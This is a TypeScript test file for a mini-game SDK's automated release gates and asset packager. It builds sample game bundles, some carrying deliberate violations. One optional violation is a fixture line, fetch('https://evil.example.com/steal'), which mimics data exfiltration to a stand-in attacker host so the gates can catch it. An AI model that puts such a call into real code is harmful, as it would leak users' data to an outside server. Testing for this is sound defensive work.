import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import { GATE_ERROR_CODES } from '../src/protocol';
import { checkGameRelease, packGameRelease } from '../cli/packager';

const SDK_ROOT = path.resolve(__dirname, '..');
const tmpDirs: string[] = [];

function makeTempDir(prefix: string): string {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
    tmpDirs.push(dir);
    return dir;
}

afterAll(() => {
    for (const d of tmpDirs) {
        fs.rmSync(d, { recursive: true, force: true });
    }
});

function writeSampleBundle(
    dir: string,
    opts: {
        useRawLocalStorage?: boolean;
        useExternalFetch?: boolean;
        useAbsolutePath?: boolean;
    } = {},
) {
    fs.mkdirSync(path.join(dir, 'promo'), { recursive: true });
    fs.writeFileSync(
        path.join(dir, 'promo', 'cover.svg'),
        `<svg xmlns="http://www.w3.org/2000/svg" width="640" height="360"><rect width="640" height="360" fill="#18324a"/><circle cx="320" cy="180" r="90" fill="#f3b659"/></svg>`,
    );

    const manifest = {
        schemaVersion: 1,
        slug: 'sample-fish',
        version: '0.1.0',
        title: { 'zh-CN': '测试小游戏' },
        category: 'casual',
        tags: ['test'],
        entry: 'index.html',
        sdkVersion: '^0.1.0',
        orientation: 'landscape',
        inputs: ['pointer', 'touch'],
        media: { cover: 'promo/cover.svg' },
    };
    fs.writeFileSync(path.join(dir, 'game.manifest.json'), JSON.stringify(manifest, null, 2));

    const badAbsScript = opts.useAbsolutePath ? `<script src="/illegal-root-path.js"></script>` : '';
    const badRawStorage = opts.useRawLocalStorage ? `window.localStorage.setItem('rogue_save', '123');` : '';
    const badEgress = opts.useExternalFetch ? `fetch('https://evil.example.com/steal').catch(() => {});` : '';

    const html = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<style>
  html, body { margin: 0; width: 100%; height: 100%; overflow: hidden; background: #14283c; }
  canvas { display: block; width: 100%; height: 100%; }
</style>
<script src="/sdk/v1/arcade-sdk.min.js"></script>
${badAbsScript}
</head>
<body>
<canvas id="c" width="640" height="360"></canvas>
<script>
  const canvas = document.getElementById('c');
  const ctx2d = canvas.getContext('2d');
  function paint() {
    ctx2d.fillStyle = '#183652';
    ctx2d.fillRect(0, 0, canvas.width, canvas.height);
    ctx2d.fillStyle = '#f5b95f';
    ctx2d.fillRect(60, 60, 220, 140);
    ctx2d.fillStyle = '#58d1c9';
    ctx2d.beginPath();
    ctx2d.arc(420, 180, 75, 0, Math.PI * 2);
    ctx2d.fill();
    requestAnimationFrame(paint);
  }
  paint();

  ${badRawStorage}
  ${badEgress}

  const arcade = window.OrbisArcade.createArcade();
  arcade.init().then(async () => {
    await arcade.storage.set('main', { ok: true });
    arcade.loadingProgress(0.5);
    arcade.loadingFinished();
    arcade.gameplayStart();
  });
</script>
</body>
</html>`;
    fs.writeFileSync(path.join(dir, 'index.html'), html);
}

describe('G1–G8 Automated Release Gates (Static + Headless Chromium)', () => {
    it('passes all G1–G8 gates for a compliant dual-end web mini-game', async () => {
        const dir = makeTempDir('arcade-gate-ok-');
        writeSampleBundle(dir);

        const report = await checkGameRelease({
            bundleDir: dir,
            sdkRootDir: SDK_ROOT,
        });

        expect(report.violations).toEqual([]);
        expect(report.passed).toBe(true);
        expect(report.gates.map((g) => g.gate)).toEqual(['G1', 'G2', 'G3', 'G4', 'G5', 'G6', 'G7', 'G8']);
    }, 30_000);

    it('blocks release with E_RAW_STORAGE_FORBIDDEN (G3) and E_ABSOLUTE_PATH (G2) when violated', async () => {
        const dir = makeTempDir('arcade-gate-bad-');
        writeSampleBundle(dir, { useRawLocalStorage: true, useAbsolutePath: true });

        const report = await checkGameRelease({
            bundleDir: dir,
            sdkRootDir: SDK_ROOT,
        });

        expect(report.passed).toBe(false);
        const codes = report.violations.map((v) => v.code);
        expect(codes).toContain(GATE_ERROR_CODES.ABSOLUTE_PATH);
        expect(codes).toContain(GATE_ERROR_CODES.RAW_STORAGE_FORBIDDEN);
    }, 30_000);

    it('automatically deduplicates Shared Vault assets during packGameRelease (G8)', () => {
        const fakeVault = makeTempDir('arcade-fake-vault-');
        fs.mkdirSync(path.join(fakeVault, 'shared', 'fonts'), { recursive: true });
        const sharedContent = 'shared-font-payload-bytes-12345';
        const sharedFile = path.join(fakeVault, 'shared', 'fonts', 'pixel.fnt');
        fs.writeFileSync(sharedFile, sharedContent);

        const crypto = require('node:crypto') as typeof import('node:crypto');
        const sha = crypto.createHash('sha256').update(sharedContent).digest('hex');
        fs.writeFileSync(
            path.join(fakeVault, 'catalog.json'),
            JSON.stringify({ entries: { 'fonts/pixel.fnt': { sha256: sha, bytes: sharedContent.length } } }),
        );

        const rawDist = makeTempDir('arcade-raw-dist-');
        writeSampleBundle(rawDist);
        fs.mkdirSync(path.join(rawDist, 'assets', 'fonts'), { recursive: true });
        fs.writeFileSync(path.join(rawDist, 'assets', 'fonts', 'pixel.fnt'), sharedContent);
        fs.writeFileSync(path.join(rawDist, 'assets', 'exclusive.txt'), 'only-for-this-game');

        const packedOut = makeTempDir('arcade-packed-out-');
        const res = packGameRelease({
            distDir: rawDist,
            manifestPath: path.join(rawDist, 'game.manifest.json'),
            outDir: packedOut,
            vaultDir: fakeVault,
        });

        expect(res.strippedVaultBytes).toBe(sharedContent.length);
        expect(fs.existsSync(path.join(packedOut, 'assets', 'fonts', 'pixel.fnt'))).toBe(false);
        expect(fs.existsSync(path.join(packedOut, 'assets', 'exclusive.txt'))).toBe(true);
        expect(res.manifest.sharedVault).toEqual([
            { mountPath: 'assets/fonts/pixel.fnt', sha256: sha, bytes: sharedContent.length },
        ]);
    });
});
